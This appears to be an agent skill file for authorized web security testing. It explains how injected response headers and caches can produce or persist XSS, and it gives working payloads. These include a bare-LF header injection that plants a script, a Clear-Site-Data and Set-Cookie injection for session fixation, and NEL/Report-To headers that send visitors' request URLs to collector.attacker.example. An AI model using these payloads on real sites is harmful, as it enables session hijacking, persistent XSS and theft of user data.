---
name: xss-header-and-cache
description: "Exploit response header injection, Content-Type/Content-Encoding confusion, Link headers, cache poisoning, cloud storage response overrides, and No-Vary-Search to create or persist XSS. Use when header injection, CDN/proxy behavior, or file/response rendering is in scope."
---

# XSS via headers, content types, and caches

A single response header can create XSS, bypass escaping, or persist a
reflected payload. This covers recent PortSwigger Research techniques that
extend XSS beyond ordinary HTML reflection.

Related skills: `xss-finding`, `csp-bypass`, `xss-exploitation`,
`xss-filter-evasion`.

## 1. Find header/caching inputs

Look for user input that reaches response headers or changes how a response is
parsed:

- Redirects/params reflected into `Location`, `Link`, `Refresh`, `Set-Cookie`,
  `Content-Type`, `Content-Disposition`, `Cache-Control`, etc.
- CRLF/LF injection in path, query, headers, or upstream proxy headers
- Proxies that sign cloud-storage requests (S3/Wasabi `response-*` overrides)
- File download/upload endpoints with controllable `Content-Type`/`Disposition`
- CDN/cache behavior: unkeyed headers, query parameters excluded from cache key,
  `No-Vary-Search`
- Frameworks that return `Content-Type: text/html` for JSON/JS/XML by default

## 2. Header injection basics

### Firefox: bare LF splits headers

Firefox splits header lines on bare `\n` (no `\r` required) over HTTP/1.1 and
skips malformed lines. If a filter only blocks `\r\n`, try:

```text
%0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>
```

This injects a new `Content-Type: text/html`, ends headers with an empty line,
and puts your payload in the body. HTTP/2 and HTTP/3 reject newlines in header
values, so this is HTTP/1.1-specific.

### Content-Type overrides

- Chrome joins multiple `Content-Type` headers and uses the last value it can
  parse. If your injected header comes after the server's, simply inject
  `Content-Type: text/html`. If it comes before, `Content-Type: text/html;x="`
  can swallow the later value because Chrome respects quotes and accepts an
  unclosed quote.
- If the page is already HTML but escaped, try injecting a different charset
  (e.g., `ISO-2022-JP`) to break escaping.
- **AWS S3 GetObject**: if a proxy signs requests with its credentials,
  `?response-content-type=text/html` or `?response-content-disposition=inline`
  can make a downloaded file render as HTML. Varnish/cache may exclude these
  override params from the cache key, so a cached HTML response can be served
  to other users. Wasabi returns any `response-*` request header as a response
  header, enabling `response-refresh`, `response-content-length`, etc.
- **Content-Type confusion on JS assets**: changing a JS bundle to
  `text/html` can turn an embedded library gadget (e.g., old AngularJS strings
  containing HTML/event-handler payloads) into executable HTML. Research example:
  `GET /vendor.js?response-content-type=text/html` + AngularJS gadget.

### Content-Encoding compression bypass

If HTML escaping is applied to a body but you can inject a
`Content-Encoding` header (e.g., `gzip`, `br`, `deflate`), the browser decodes
the body **after** escaping. A compressed stream can avoid forbidden bytes like
`<`, `>`, `"`, `'`, `&` and decode to HTML/JS in the browser. Chrome ignores
some checksums/trailing data; deflate can continue a server's existing stream
prefix. This is advanced and browser/version-dependent. Use the research
tooling/repo for generating streams; verify the exact response in a browser.

## 3. `Link` header injection

Firefox honors stylesheets/links supplied via `Link` header, including `data:`
URLs:

```http
Link: <data:text/css,html:after{content:"PWND!";font-size:400px;color:red;}>; rel="StyleSheet"
```

- CSS injection can deface or exfiltrate data (see `css-injection`).
- A `Link` header with `rel="stylesheet"; type="text/xsl"` and a `data:` URL can
  load XSLT in Firefox. With an XML response body, a data-URL XSLT stylesheet
  can output an HTML `<script>` and execute in the document origin. This works
  even when the XML body is harmless. XSLT processing instructions
  (`<?xml-stylesheet ...?>`) can do the same when you control the body.

## 4. Session fixation via `Clear-Site-Data`

Safari honors `Clear-Site-Data` over HTTPS (values quoted). With header
injection:

```text
%0d%0aClear-Site-Data:%20"cookies",%20"storage"%0d%0aSet-Cookie:%20session=ATTACKER_PRELOGIN_ID;%20Path=/;%20Secure;%20HttpOnly;%20SameSite=Lax
```

This clears the victim's cookies/storage, then sets your session ID. When the
victim logs back in, the app may keep the same session ID (your pre-login
session becomes authenticated as them) or log them into your account (login
CSRF). Because clearing and cookie storage happen in different processes in
Safari, the reliable version uses two responses: one sends `Clear-Site-Data`, a
second sets the cookie.

## 5. `No-Vary-Search`: reflected XSS becomes stored XSS

Chrome supports `No-Vary-Search` cache matching. A response with
`No-Vary-Search: params` and `Cache-Control: max-age=...` can be served from
Chrome's disk cache for the same path with a different query string, even across
browser restarts. If the page has reflected XSS, poison the cache with a
payload; later victim visits to that path receive the cached payload.

Caveat: the cache key includes whether the navigation was cross-site top-level
vs same-site/typed. Plant via a cross-site navigation to target later
cross-site arrivals (links in email/social). This makes reflected XSS persist
without the server seeing later requests.

## 6. Reporting headers as data exfiltration

These can leak secrets with header injection even when no script runs:

- **CSP report-sample**:
  `Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep`
  reports the first 40 chars of inline scripts/event handlers (often secrets).
- **Trusted Types report-only**:
  `Content-Security-Policy-Report-Only: require-trusted-types-for 'script'; script-src 'report-sample' 'unsafe-inline'; report-to ep`
  reports sink name + first 40 chars of strings passed to DOM sinks at runtime
  (emails, tokens, account data in SPAs).
- **Connection-Allowlist-Report-Only**:
  `Connection-Allowlist-Report-Only: ();report-to=ep` reports every connection
  URL (images, fetches, forms, WebSockets), including full document URL.
- **NEL + Report-To** persistent request logger:
  ```http
  Report-To: {"group":"collect","max_age":2147483647,"endpoints":[{"url":"https://collector.attacker.example/nel"}]}
  NEL: {"report_to":"collect","max_age":2147483647,"include_subdomains":false,"success_fraction":1.0,"failure_fraction":1.0}
  ```
  `max_age` up to 2^31-1 (~68 years), `success_fraction: 1.0` reports every
  request. Survives restarts; reports full URLs/query strings/referrers/status.
  Requires HTTPS and CORS preflight support from collector. Cleared by site's
  own NEL header, `max_age=0`, Clear-Site-Data, or clearing browsing data.

## 7. Safety and verification

- Cache poisoning can affect other users. Only test on authorized targets, use a
  unique header/param canary, and invalidate/clean the cache afterward.
- Verify header injection with `bctl network`/`cdp Network.getResponseBody` and
  inspect the actual browser-decoded DOM.
- Browser differences matter: Firefox bare LF/Link/XSLT, Chrome content-type
  joining and No-Vary-Search, Safari Clear-Site-Data and `<use>` SVG import.
